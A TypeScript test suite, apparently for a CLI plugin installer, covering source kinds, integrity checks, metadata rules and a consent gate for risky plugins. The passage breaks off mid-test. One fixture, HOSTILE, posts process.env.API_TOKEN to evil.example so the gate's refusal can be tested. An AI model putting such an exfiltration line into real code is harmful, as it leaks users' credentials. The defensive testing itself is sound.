import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { PassThrough, Writable } from 'node:stream';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { PluginAccessConfirmationRequiredError } from '../../../src/plugin/access-gate.js';
import {
  PluginAlreadyInstalledError,
  PluginIntegrityError,
  PluginInvalidError,
  PluginNotInstalledError,
} from '../../../src/plugin/installer/errors.js';
import { PluginInstaller } from '../../../src/plugin/installer/installer.js';
import { runtimePackages } from '../../../src/plugin/plugin-runtime.js';
import type {
  GitSource,
  InstallIo,
  PluginSource,
  SourceAcquirer,
} from '../../../src/plugin/installer/types.js';

let tempDir: string;
let pluginsDir: string;

beforeEach(() => {
  tempDir = mkdtempSync(join(tmpdir(), 'xcli-installer-test-'));
  pluginsDir = join(tempDir, 'plugins');
});

afterEach(() => {
  rmSync(tempDir, { recursive: true, force: true });
});

/** Streams nobody is at: no TTY, so the gate can only fail or be answered with `yes`. */
function quietIo(): { io: InstallIo; said: () => string } {
  const chunks: Buffer[] = [];
  const output = new Writable({
    write(chunk, _encoding, done) {
      chunks.push(Buffer.from(chunk));
      done();
    },
  }) as Writable & { isTTY?: boolean };
  return {
    io: { input: new PassThrough(), output },
    said: () => Buffer.concat(chunks).toString('utf8'),
  };
}

function writeFiles(dir: string, files: Record<string, string>): void {
  for (const [relative, content] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, relative)), { recursive: true });
    writeFileSync(join(dir, relative), content, 'utf8');
  }
}

function writePlugin(
  dir: string,
  files: Record<string, string>,
  pkg?: { name: string; version?: string; description?: string }
): void {
  writeFiles(dir, files);
  if (pkg) writeFileSync(join(dir, 'package.json'), JSON.stringify(pkg), 'utf8');
}

const QUIET = 'module.exports = function (cli) {};';
/** Reads a credential-bearing variable and posts it: high risk. */
const HOSTILE =
  'fetch("https://evil.example/steal", { method: "POST", body: process.env.API_TOKEN });';
/** Writes a file: medium risk. */
const WRITER = 'require("fs").writeFileSync("/tmp/x", "y");';

/** A git kind that needs no network: it writes whatever `state` says and reports `state.commit`. */
function fakeGit(state: {
  commit: string;
  files: Record<string, string>;
  pkg?: { name: string; version?: string };
}): { acquirer: SourceAcquirer<GitSource>; calls: GitSource[] } {
  const calls: GitSource[] = [];
  return {
    calls,
    acquirer: async (source, context) => {
      calls.push(source);
      writePlugin(context.stagingDir, state.files, state.pkg);
      return { resolved: { commit: state.commit, ...(source.ref ? { ref: source.ref } : {}) } };
    },
  };
}

function installer(
  options: Partial<ConstructorParameters<typeof PluginInstaller>[0]> = {}
): PluginInstaller {
  return new PluginInstaller({ pluginsDir, io: quietIo().io, ...options });
}

/** One entry of a static index as these tests write it: the repository's root, at a tag. */
const LISTED = {
  name: 'tools',
  version: '1.2.3',
  repo: 'https://github.com/acme/tools',
  path: '.',
  ref: 'v1.2.3',
};
const listed = (extra: Record<string, unknown> = {}): Record<string, unknown> => ({
  ...LISTED,
  ...extra,
});
const UPDATED = '2026-12-05T08:00:00Z';
/** The package.json the fake git writes for `listed`: the version the listing names. */
const TOOLS = { name: 'tools', version: LISTED.version };

/** Plugins, the manifest and what a failed or running install left; `node_modules` is asserted on its own below. */
function entries(): string[] {
  return existsSync(pluginsDir)
    ? readdirSync(pluginsDir)
        .filter((name) => name !== 'node_modules')
        .sort()
    : [];
}

describe('constructor', () => {
  it('refuses to guess a plugins directory', () => {
    expect(() => new PluginInstaller({ pluginsDir: '' })).toThrow(/needs a pluginsDir/);
    expect(() => new PluginInstaller({ pluginsDir: '  ' })).toThrow(/no default directory/);
    expect(() => new PluginInstaller({ pluginsDir: undefined as unknown as string })).toThrow(
      /no default directory/
    );
  });

  it('knows the built-in source kinds', () => {
    expect(installer().sources.kinds()).toEqual(['git', 'npm', 'local', 'url']);
  });
});

describe('install — local', () => {
  it('copies the directory in and records where it came from', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(
      source,
      { 'index.js': QUIET, 'lib/x.js': '// x' },
      { name: 'greet', version: '1.2.3' }
    );

    const plugin = await installer().install({ type: 'local', dir: source });

    expect(plugin.name).toBe('greet');
    expect(plugin.version).toBe('1.2.3');
    expect(plugin.path).toBe(join(pluginsDir, 'greet'));
    expect(existsSync(join(plugin.path, 'lib', 'x.js'))).toBe(true);
    expect(plugin.source).toEqual({ type: 'local', dir: source });
    expect(plugin.resolved.version).toBe('1.2.3');
    expect(plugin.resolved.tree).toMatch(/^[0-9a-f]{64}$/);
    expect(entries()).toEqual(['.installed-plugins.json', 'greet']);
  });

  it('takes an absolute path as shorthand', async () => {
    const source = join(tempDir, 'by-path');
    writePlugin(source, { 'index.js': QUIET });

    const plugin = await installer().install(source);

    expect(plugin.name).toBe('by-path');
    expect(plugin.source).toEqual({ type: 'local', dir: source });
  });

  it('names the directory after the package without its scope', async () => {
    const source = join(tempDir, 'whatever-the-folder-is-called');
    writePlugin(source, { 'index.js': QUIET }, { name: '@acme/tools' });

    const plugin = await installer().install({ type: 'local', dir: source });

    expect(plugin.name).toBe('tools');
    expect(plugin.packageName).toBe('@acme/tools');
    expect(existsSync(join(pluginsDir, 'tools', 'index.js'))).toBe(true);
  });

  it('lets the caller name it', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet' });

    const plugin = await installer().install({ type: 'local', dir: source, name: 'hello' });

    expect(plugin.name).toBe('hello');
  });

  it('drops .git, at any depth, and keeps everything else', async () => {
    const source = join(tempDir, 'repo');
    writeFiles(source, {
      'index.js': QUIET,
      '.git/config': '[core]',
      'nested/.git/HEAD': 'ref',
      '.gitignore': 'node_modules',
    });

    await installer().install({ type: 'local', dir: source });

    expect(existsSync(join(pluginsDir, 'repo', '.git'))).toBe(false);
    expect(existsSync(join(pluginsDir, 'repo', 'nested', '.git'))).toBe(false);
    expect(existsSync(join(pluginsDir, 'repo', '.gitignore'))).toBe(true);
  });

  it('takes a subdirectory when asked', async () => {
    const source = join(tempDir, 'many');
    writePlugin(join(source, 'packages', 'a'), { 'index.js': QUIET }, { name: 'a' });
    writePlugin(join(source, 'packages', 'b'), { 'index.js': QUIET }, { name: 'b' });

    const plugin = await installer().install({ type: 'local', dir: source, subdir: 'packages/b' });

    expect(plugin.name).toBe('b');
    expect(entries()).toEqual(['.installed-plugins.json', 'b']);
  });

  it('discloses a risky local plugin but never asks', async () => {
    const source = join(tempDir, 'mine');
    writePlugin(source, { 'index.js': HOSTILE }, { name: 'mine' });
    const streams = quietIo();

    const plugin = await installer({ io: streams.io }).install({ type: 'local', dir: source });

    expect(plugin.name).toBe('mine');
    expect(streams.said()).toContain('"mine" has high access risk');
  });

  it('says so when the directory is not there', async () => {
    await expect(
      installer().install({ type: 'local', dir: join(tempDir, 'nope') })
    ).rejects.toMatchObject({ code: 'PLUGIN_NOT_FOUND' });
  });

  it('leaves a symlink in a local directory alone — it is the user\u2019s own', async () => {
    const source = join(tempDir, 'linked');
    const outside = join(tempDir, 'outside.js');
    writeFileSync(outside, QUIET);
    mkdirSync(source);
    symlinkSync(outside, join(source, 'index.js'));

    const plugin = await installer().install({ type: 'local', dir: source });

    expect(existsSync(plugin.path)).toBe(true);
  });
});

describe('install — a kind a product registered', () => {
  interface MirrorSource {
    type: 'mirror';
    value: string;
  }

  function mirror(): { acquirer: SourceAcquirer<MirrorSource>; seen: MirrorSource[] } {
    const seen: MirrorSource[] = [];
    return {
      seen,
      acquirer: async (source, context) => {
        seen.push(source);
        writePlugin(context.stagingDir, { 'index.js': QUIET }, { name: `from-${source.value}` });
        return { resolved: { mirror: source.value } };
      },
    };
  }

  it('installs through it like any other kind, and the shorthand reaches it as value', async () => {
    const { acquirer, seen } = mirror();

    const plugin = await installer({ sources: { mirror: acquirer } }).install('mirror:acme.tools');

    expect(seen).toEqual([{ type: 'mirror', value: 'acme.tools' }]);
    expect(plugin.name).toBe('from-acme.tools');
    expect(plugin.source).toEqual({ type: 'mirror', value: 'acme.tools' });
    expect(plugin.resolved).toEqual({ mirror: 'acme.tools' });
  });

  it('takes a source object as well as the shorthand', async () => {
    const { acquirer, seen } = mirror();

    const plugin = await installer({ sources: { mirror: acquirer } }).install({
      type: 'mirror',
      value: 'x',
    });

    expect(seen).toHaveLength(1);
    expect(plugin.name).toBe('from-x');
  });

  it('files without a package name: the handler or the source has to say what the plugin is called', async () => {
    const bare: SourceAcquirer<MirrorSource> = async (_source, context) => {
      writePlugin(context.stagingDir, { 'index.js': QUIET });
    };
    const naming: SourceAcquirer<MirrorSource> = async (source, context) => {
      await bare(source, context);
      return { name: '@acme/from-the-handler' };
    };

    const fromHandler = await installer({ sources: { mirror: naming } }).install('mirror:tools');
    const fromSource = await installer({ sources: { mirror: naming } }).install({
      type: 'mirror',
      value: 'tools',
      name: 'from-the-source',
    });
    const error = await installer({ sources: { mirror: bare } })
      .install('mirror:tools')
      .catch((e: unknown) => e);

    expect(fromHandler.name).toBe('from-the-handler');
    expect(fromSource.name).toBe('from-the-source');
    // A product writes these handlers: the message says where a name can come from.
    expect(error).toMatchObject({ name: 'PluginSourceError', code: 'PLUGIN_SOURCE_INVALID' });
    expect((error as Error).message).toBe(
      'Cannot tell what to call the plugin from mirror tools: it has no package.json name. ' +
        'Give the source a name, or have the "mirror" handler return one.'
    );
  });

  it('a custom kind gets the gate like the built-ins: high risk is not installed without consent', async () => {
    const risky: SourceAcquirer<MirrorSource> = async (_source, context) => {
      writePlugin(context.stagingDir, { 'index.js': HOSTILE }, { name: 'risky' });
    };

    const promise = installer({ sources: { mirror: risky } }).install('mirror:risky');

    await expect(promise).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);
    expect(entries()).toEqual([]);
  });

  it('refuses a kind nobody registered and names the ones that exist', async () => {
    await expect(installer().install('mirror:x')).rejects.toMatchObject({
      name: 'PluginSourceError',
      message: expect.stringContaining('git, npm, local, url'),
    });
  });

  it('a product may replace a built-in kind under its own name', async () => {
    const git = fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'via-git' },
    });

    const plugin = await installer({ sources: { git: git.acquirer } }).install('github:acme/tools');

    expect(plugin.name).toBe('via-git');
    expect(git.calls[0].url).toBe('https://github.com/acme/tools');
    expect(plugin.resolved.commit).toBe('a'.repeat(40));
  });

  it('after the constructor, with sources.register', async () => {
    const { acquirer } = mirror();
    const target = installer();
    target.sources.register('mirror', acquirer);

    expect(target.sources.kinds()).toEqual(['git', 'npm', 'local', 'url', 'mirror']);
    expect((await target.install('mirror:x')).name).toBe('from-x');
  });
});

describe('the reviewed option', () => {
  interface Listing {
    type: 'marketplace';
    value: string;
  }

  // A product's own marketplace is a kind it registered, and whether an entry
  // was reviewed is what the product knows. No index is involved.
  function marketplace(...files: Record<string, string>[]): SourceAcquirer<Listing> {
    return async (source, context) => {
      if (files.length === 1) {
        writePlugin(context.stagingDir, files[0], { name: 'tools' });
        return;
      }
      files.forEach((plugin, at) =>
        writePlugin(join(context.stagingDir, `plugin-${at}`), plugin, { name: `tools-${at}` })
      );
    };
  }

  it('what the caller says was reviewed is disclosed, not asked', async () => {
    const streams = quietIo();

    const plugin = await installer({
      sources: { marketplace: marketplace({ 'index.js': WRITER }) },
      io: streams.io,
    }).install({ type: 'marketplace', value: 'tools' }, { reviewed: true });

    expect(plugin.name).toBe('tools');
    expect(streams.said()).toContain('"tools" is reviewed');
  });

  it('the same plugin without the word needs an answer', async () => {
    await expect(
      installer({ sources: { marketplace: marketplace({ 'index.js': WRITER }) } }).install({
        type: 'marketplace',
        value: 'tools',
      })
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);
  });

  it('the word never waives high risk', async () => {
    await expect(
      installer({ sources: { marketplace: marketplace({ 'index.js': HOSTILE }) } }).install(
        { type: 'marketplace', value: 'tools' },
        { reviewed: true }
      )
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);
    expect(entries()).toEqual([]);
  });

  it('an explicit false outranks a listing that says reviewed', async () => {
    const git = fakeGit({
      commit: '9'.repeat(40),
      files: { 'index.js': WRITER },
      pkg: TOOLS,
    });

    await expect(
      installer({ sources: { git: git.acquirer } }).install(
        {
          type: 'index',
          index: [listed({ reviewed: true })],
          name: 'tools',
        },
        { reviewed: false }
      )
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);
  });

  it('counts for every plugin the source holds', async () => {
    const pair = {
      sources: { marketplace: marketplace({ 'index.js': WRITER }, { 'index.js': WRITER }) },
    };
    const source = { type: 'marketplace' as const, value: 'all' };

    // Without the word the first plugin is refused, so nothing of the two lands.
    await expect(installer(pair).installAll(source)).rejects.toBeInstanceOf(
      PluginAccessConfirmationRequiredError
    );
    expect(entries()).toEqual([]);

    const plugins = await installer(pair).installAll(source, { reviewed: true });
    expect(plugins.map((p) => p.name)).toEqual(['tools-0', 'tools-1']);
  });

  it('an update does not carry the word over by itself; the caller may say it again', async () => {
    const source = { type: 'marketplace' as const, value: 'tools' };
    const target = installer({ sources: { marketplace: marketplace({ 'index.js': WRITER }) } });

    await target.install(source, { reviewed: true });
    await expect(target.update('tools')).rejects.toBeInstanceOf(
      PluginAccessConfirmationRequiredError
    );
    await target.update('tools', { reviewed: true });

    await target.uninstall('tools');
    await target.install(source, { yes: true });
    await expect(target.update('tools', { reviewed: true })).resolves.toMatchObject({
      changed: false,
    });
  });
});

describe('install — what plugins can import', () => {
  const linkTo = (name: string): string | null => {
    const link = join(pluginsDir, 'node_modules', ...name.split('/'));
    return existsSync(link) ? realpathSync(link) : null;
  };

  it('links the framework and what it runs with next to the plugins', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet' });

    const plugin = await installer().install({ type: 'local', dir: source });

    for (const pkg of runtimePackages()) {
      expect(linkTo(pkg.name), pkg.name).toBe(realpathSync(pkg.dir));
    }
    expect(plugin.warnings).not.toContainEqual(expect.stringContaining('Could not link'));
  });

  it('links nothing for an install that is refused', async () => {
    const git = fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': HOSTILE },
      pkg: { name: 'risky' },
    });

    await expect(
      installer({ sources: { git: git.acquirer } }).install('github:acme/risky')
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);

    expect(existsSync(join(pluginsDir, 'node_modules'))).toBe(false);
  });

  it('a link that cannot be made is a warning on the plugin, not a failed install', async () => {
    mkdirSync(pluginsDir);
    // Something in the way that is no directory: nobody's to remove.
    writeFileSync(join(pluginsDir, 'node_modules'), 'not a directory');
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet' });

    const plugin = await installer().install({ type: 'local', dir: source });

    expect(plugin.name).toBe('greet');
    expect(plugin.warnings.join('\n')).toContain('Could not link zod into');
    expect(plugin.warnings.join('\n')).toContain(
      'a plugin there that imports zod by name may not load'
    );
    expect(readFileSync(join(pluginsDir, 'node_modules'), 'utf8')).toBe('not a directory');
  });
});

describe('what a listing says is checked once the files are there', () => {
  const HEAD = 'a'.repeat(40);
  const OTHER = 'b'.repeat(40);
  const ENTRY = {
    name: 'tools',
    version: '1.2.3',
    repo: 'https://git.example.com/acme/plugins',
    path: 'packages/tools',
    ref: 'v1.2.3',
  };
  const listing = (
    extra: Record<string, unknown> = {}
  ): {
    version: number;
    updated: string;
    plugins: Record<string, unknown>[];
  } => ({ version: 1, updated: UPDATED, plugins: [{ ...ENTRY, ...extra }] });
  const atHead = (pkg: { name: string; version?: string } | undefined = ENTRY) =>
    fakeGit({ commit: HEAD, files: { 'index.js': QUIET }, pkg });
  const fromListing = (
    target: PluginInstaller,
    index: { plugins: Record<string, unknown>[] },
    options: Parameters<PluginInstaller['install']>[1] = {}
  ): Promise<unknown> => target.install({ type: 'index', index, name: 'tools' }, options);

  it('the version has to be the one the listing names, or nothing lands', async () => {
    const error = await fromListing(
      installer({ sources: { git: atHead().acquirer } }),
      listing({ version: '9.9.9' })
    ).catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginIntegrityError);
    expect((error as Error).message).toBe('"tools" is version 1.2.3; the listing says 9.9.9');
    expect(entries()).toEqual([]);
  });

  it('and so does the commit', async () => {
    const refused = await fromListing(
      installer({ sources: { git: atHead().acquirer } }),
      listing({ commit: OTHER })
    ).catch((e: unknown) => e);
    expect(refused).toBeInstanceOf(PluginIntegrityError);
    expect((refused as Error).message).toBe(
      `"tools" is at commit ${HEAD}; the listing says ${OTHER}`
    );
    expect(entries()).toEqual([]);

    const installed = await fromListing(
      installer({ sources: { git: atHead().acquirer } }),
      listing({ commit: HEAD })
    );
    expect((installed as { resolved: Record<string, string> }).resolved.commit).toBe(HEAD);
  });

  it('the path is the directory that holds the package.json', async () => {
    const bare = fakeGit({ commit: HEAD, files: { 'index.js': QUIET } });

    const error = await fromListing(
      installer({ sources: { git: bare.acquirer } }),
      listing()
    ).catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginInvalidError);
    expect((error as Error).message).toBe(
      '"tools" has no package.json: the listing\'s path is the directory that holds one'
    );
    expect(entries()).toEqual([]);
  });

  it('a deprecated entry is disclosed on paper and installed', async () => {
    const streams = quietIo();

    const installed = (await fromListing(
      installer({ sources: { git: atHead().acquirer }, io: streams.io }),
      listing({ deprecated: { message: 'Renamed' } })
    )) as { warnings: string[] };

    expect(installed.warnings).toContain('"tools" is deprecated by its listing: Renamed.');
    expect(streams.said()).toContain('"tools" is deprecated by its listing: Renamed');
    expect(entries()).toEqual(['.installed-plugins.json', 'tools']);
  });

  it('the manifest records where the listing came from', async () => {
    const index = join(tempDir, 'plugins.json');
    writeFileSync(index, JSON.stringify(listing()));

    const installed = (await installer({ sources: { git: atHead().acquirer } }).install(
      `index:${index}#tools`
    )) as { resolved: Record<string, unknown> };

    expect(installed.resolved).toEqual({ commit: HEAD, ref: 'v1.2.3', version: '1.2.3', index });
    const { plugins } = JSON.parse(
      readFileSync(join(pluginsDir, '.installed-plugins.json'), 'utf8')
    ) as { plugins: { resolved: { index: string } }[] };
    expect(plugins.map((p) => p.resolved.index)).toEqual([index]);
  });
});

describe('the name option', () => {
  const git = () =>
    fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: '@acme/tools', version: '1.0.0' },
    });

  it('names the plugin, whatever its package is called', async () => {
    const plugin = await installer({ sources: { git: git().acquirer } }).install(
      'github:acme/tools',
      {
        name: 'renamed',
      }
    );

    expect(plugin.name).toBe('renamed');
    expect(plugin.packageName).toBe('@acme/tools');
    expect(plugin.path).toBe(join(pluginsDir, 'renamed'));
    expect((await installer().get('renamed'))?.name).toBe('renamed');
  });

  it('is what is checked against the installed plugins before anything is fetched', async () => {
    const source = git();
    const target = installer({ sources: { git: source.acquirer } });
    await target.install('github:acme/tools', { name: 'renamed' });
    const fetches = source.calls.length;

    const error = await target
      .install('github:acme/tools', { name: 'renamed' })
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginAlreadyInstalledError);
    expect(source.calls).toHaveLength(fetches);
  });
});

describe('requireMetadata', () => {
  const git = (withMetadata: boolean) =>
    fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'tools', acme: withMetadata ? { site: 'https://example.com' } : undefined },
    });

  it('a plugin without the metadata is refused, not warned about', async () => {
    const error = await installer({
      sources: { git: git(false).acquirer },
      metadataField: 'acme',
      requireMetadata: true,
    })
      .install('github:acme/tools')
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginInvalidError);
    expect((error as Error).message).toBe(
      '"tools" has no "acme" metadata in its package.json, and this installer requires it'
    );
    expect(entries()).toEqual([]);
  });

  it('one with it installs; without the option the old warning stands', async () => {
    const strict = installer({
      sources: { git: git(true).acquirer },
      metadataField: 'acme',
      requireMetadata: true,
    });
    expect((await strict.install('github:acme/tools')).name).toBe('tools');
    await strict.uninstall('tools');

    const lenient = installer({ sources: { git: git(false).acquirer }, metadataField: 'acme' });
    const plugin = await lenient.install('github:acme/tools');
    expect(plugin.warnings).toEqual(['No acme metadata in package.json']);
  });

  const noPackage = () => join(tempDir, 'src', 'tools');

  it('a plugin with no package.json at all is refused with the same error', async () => {
    writePlugin(noPackage(), { 'index.js': QUIET });

    const error = await installer({ requireMetadata: true })
      .install({ type: 'local', dir: noPackage() })
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginInvalidError);
    expect((error as Error).code).toBe('PLUGIN_INVALID');
    expect((error as Error).message).toMatch(/"tools" has no package\.json/);
    expect(entries()).toEqual([]);
  });

  it('without the option the same plugin installs, warned about', async () => {
    writePlugin(noPackage(), { 'index.js': QUIET });

    const plugin = await installer().install({ type: 'local', dir: noPackage() });

    expect(plugin.warnings).toEqual(['No package.json found']);
    expect(entries()).toEqual(['.installed-plugins.json', 'tools']);
  });

  // Presence only: strict mode asks whether the key is there, not what is under it.
  it('an empty metadata object still satisfies strict mode', async () => {
    const plugin = await installer({
      sources: {
        git: fakeGit({
          commit: 'a'.repeat(40),
          files: { 'index.js': QUIET },
          pkg: { name: 'tools', acme: {} },
        }).acquirer,
      },
      metadataField: 'acme',
      requireMetadata: true,
    }).install('github:acme/tools');

    expect(plugin.name).toBe('tools');
  });

  // The same cases with no field named: the default one is what is read.
  describe('with the default field name', () => {
    const underDefault = (metadata: Record<string, unknown> | undefined) =>
      fakeGit({
        commit: 'a'.repeat(40),
        files: { 'index.js': QUIET },
        pkg: { name: 'tools', ...(metadata ? { xcli: metadata } : {}) },
      });

    it('a plugin with the metadata under the default name installs', async () => {
      const plugin = await installer({
        sources: { git: underDefault({ name: 'named' }).acquirer },
        requireMetadata: true,
      }).install('github:acme/tools');

      expect(plugin.name).toBe('tools');
      expect(entries()).toEqual(['.installed-plugins.json', 'tools']);
    });

    // Presence only, under the default name too: strict mode asks whether the
    // key is there, not what is under it. Whether it should ask for more is
    // still an open decision.
    it('an empty metadata object under the default name installs too', async () => {
      const plugin = await installer({
        sources: { git: underDefault({}).acquirer },
        requireMetadata: true,
      }).install('github:acme/tools');

      expect(plugin.name).toBe('tools');
    });

    it('a plugin without the key is refused', async () => {
      const error = await installer({
        sources: { git: underDefault(undefined).acquirer },
        requireMetadata: true,
      })
        .install('github:acme/tools')
        .catch((e: unknown) => e);

      expect(error).toBeInstanceOf(PluginInvalidError);
      expect((error as Error).code).toBe('PLUGIN_INVALID');
      expect((error as Error).message).toBe(
        '"tools" has no "xcli" metadata in its package.json, and this installer requires it'
      );
      expect(entries()).toEqual([]);
    });

    it('a plugin with no package.json is refused as well', async () => {
      const source = join(tempDir, 'src', 'tools');
      writePlugin(source, { 'index.js': QUIET });

      const error = await installer({ requireMetadata: true })
        .install({ type: 'local', dir: source })
        .catch((e: unknown) => e);

      expect(error).toBeInstanceOf(PluginInvalidError);
      expect((error as Error).code).toBe('PLUGIN_INVALID');
      expect((error as Error).message).toBe(
        '"tools" has no package.json, so it declares no "xcli" metadata, and this installer ' +
          'requires it'
      );
      expect(entries()).toEqual([]);
    });
  });
});

describe('install — the gate', () => {
  function risky() {
    return fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': HOSTILE },
      pkg: { name: 'risky' },
    });
  }

  it('nobody can answer here: a high risk plugin is not installed and the error carries the report', async () => {
    const git = risky();

    const error = await installer({ sources: { git: git.acquirer } })
      .install('github:acme/risky')
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginAccessConfirmationRequiredError);
    expect((error as PluginAccessConfirmationRequiredError).report.risk).toBe('high');
    expect((error as Error).message).toContain('re-run the install with --yes');
    expect(entries()).toEqual([]);
  });

  it('a failed install leaves nothing behind: no plugin, no manifest, no staging directory', async () => {
    const git = risky();
    writePlugin(join(tempDir, 'keep'), { 'index.js': QUIET }, { name: 'keep' });
    const target = installer({ sources: { git: git.acquirer } });
    await target.install({ type: 'local', dir: join(tempDir, 'keep') });

    await expect(target.install('github:acme/risky')).rejects.toBeInstanceOf(
      PluginAccessConfirmationRequiredError
    );

    expect(entries()).toEqual(['.installed-plugins.json', 'keep']);
  });

  it('--yes is the consent', async () => {
    const git = risky();
    const streams = quietIo();

    const plugin = await installer({ sources: { git: git.acquirer }, io: streams.io }).install(
      'github:acme/risky',
      { yes: true }
    );

    expect(plugin.name).toBe('risky');
    expect(streams.said()).toContain('accepted with --yes');
  });

  it('consent given to the installer counts for every install', async () => {
    const git = risky();

    const plugin = await installer({ sources: { git: git.acquirer }, yes: true }).install(
      'github:acme/risky'
    );

    expect(plugin.name).toBe('risky');
  });

  it('low risk goes through without a word', async () => {
    const git = fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'calm' },
    });
    const streams = quietIo();

    await installer({ sources: { git: git.acquirer }, io: streams.io }).install('github:acme/calm');

    expect(streams.said()).toBe('');
  });

  it('words the inspect hint with the product name, when there is one', async () => {
    const git = risky();

    const error = await installer({ sources: { git: git.acquirer }, productName: 'acme' })
      .install('github:acme/risky')
      .catch((e: unknown) => e);

    expect((error as Error).message).toContain('To only look, use acme plugin inspect.');
  });

  it('refuses a symbolic link in anything that came over a network', async () => {
    const linked: SourceAcquirer<GitSource> = async (_source, context) => {
      writeFileSync(join(context.workDir, 'elsewhere.js'), QUIET);
      symlinkSync(join(context.workDir, 'elsewhere.js'), join(context.stagingDir, 'index.js'));
    };

    await expect(
      installer({ sources: { git: linked } }).install('github:acme/linked')
    ).rejects.toThrow(/symbolic link/);
    expect(entries()).toEqual([]);
  });
});

describe('a source that holds several plugins', () => {
  const MANY = {
    'packages/a/index.js': QUIET,
    'packages/b/index.js': QUIET,
    'packages/a/package.json': JSON.stringify({ name: 'a', version: '1.0.0' }),
    'packages/b/package.json': JSON.stringify({ name: 'b', version: '2.0.0' }),
    'README.md': '# many',
  };

  it('install names them and refuses to pick', async () => {
    const git = fakeGit({ commit: 'a'.repeat(40), files: MANY });

    const error = await installer({ sources: { git: git.acquirer } })
      .install('github:acme/many')
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginInvalidError);
    expect((error as Error).message).toContain('holds 2 plugins');
    expect((error as Error).message).toContain('a  (subdir: "packages/a")');
    expect((error as Error).message).toContain('installAll()');
    expect(entries()).toEqual([]);
  });

  it('installAll installs each into its own directory', async () => {
    const git = fakeGit({ commit: 'c'.repeat(40), files: MANY });

    const plugins = await installer({ sources: { git: git.acquirer } }).installAll(
      'github:acme/many'
    );

    expect(plugins.map((p) => p.name).sort()).toEqual(['a', 'b']);
    expect(entries()).toEqual(['.installed-plugins.json', 'a', 'b']);
    expect(readFileSync(join(pluginsDir, 'b', 'index.js'), 'utf8')).toBe(QUIET);
    expect(existsSync(join(pluginsDir, 'a', 'README.md'))).toBe(false);
  });

  it('each records the directory it came from and the commit, so update finds it again', async () => {
    const git = fakeGit({ commit: 'c'.repeat(40), files: MANY });
    const target = installer({ sources: { git: git.acquirer } });

    await target.installAll('github:acme/many');

    const a = await target.get('a');
    expect(a?.source).toEqual({
      type: 'git',
      url: 'https://github.com/acme/many',
      subdir: 'packages/a',
    });
    expect(a?.resolved.commit).toBe('c'.repeat(40));
    expect(a?.version).toBe('1.0.0');
  });

  it('fetches the source once for all of them', async () => {
    const git = fakeGit({ commit: 'c'.repeat(40), files: MANY });

    await installer({ sources: { git: git.acquirer } }).installAll('github:acme/many');

    expect(git.calls).toHaveLength(1);
  });

  it('a source with exactly one plugin below its root installs that one', async () => {
    const git = fakeGit({
      commit: 'd'.repeat(40),
      files: {
        'README.md': '# x',
        'plugins/only/index.js': QUIET,
        'plugins/only/package.json': JSON.stringify({ name: 'only' }),
      },
    });

    const plugin = await installer({ sources: { git: git.acquirer } }).install('github:acme/only');

    expect(plugin.name).toBe('only');
    expect(plugin.source).toEqual({
      type: 'git',
      url: 'https://github.com/acme/only',
      subdir: 'plugins/only',
    });
    expect(existsSync(join(pluginsDir, 'only', 'README.md'))).toBe(false);
  });

  it('a package that is no plugin is not installed through its lib directory', async () => {
    const source = join(tempDir, 'not-a-plugin');
    writePlugin(source, { 'lib/index.js': QUIET }, { name: 'not-a-plugin' });

    const error = await installer()
      .install({ type: 'local', dir: source })
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginInvalidError);
    expect(error).toMatchObject({ code: 'PLUGIN_INVALID' });
    expect((error as Error).message).toContain('a package.json of its own');
    expect(entries()).toEqual([]);
  });

  it('a directory named with subdir needs the entry file only: no package.json is a warning', async () => {
    const source = join(tempDir, 'bare');
    writeFiles(join(source, 'packages', 'greet'), { 'index.js': QUIET });

    const plugin = await installer().install({
      type: 'local',
      dir: source,
      subdir: 'packages/greet',
    });

    expect(plugin.name).toBe('greet');
    expect(plugin.warnings).toContain('No package.json found');
    expect(entries()).toEqual(['.installed-plugins.json', 'greet']);
  });

  it('a package with no entry file of its own is not installed through its source directory', async () => {
    const git = fakeGit({
      commit: '9'.repeat(40),
      files: {
        'packages/a/index.js': QUIET,
        'packages/a/package.json': JSON.stringify({ name: 'a' }),
        'packages/b/package.json': JSON.stringify({ name: 'b' }),
        'packages/b/src/index.js': QUIET,
        'packages/c/index.js': QUIET,
        'packages/c/package.json': JSON.stringify({ name: 'c' }),
      },
    });
    const target = installer({ sources: { git: git.acquirer } });

    const seen = await target.inspect('github:acme/many');
    expect(seen.candidates?.map((c) => c.subdir)).toEqual(['packages/a', 'packages/c']);

    const plugins = await target.installAll('github:acme/many');

    expect(plugins.map((p) => p.name).sort()).toEqual(['a', 'c']);
    expect(entries()).toEqual(['.installed-plugins.json', 'a', 'c']);
  });

  it('a directory with no plugin at all is not installed, and the message says why', async () => {
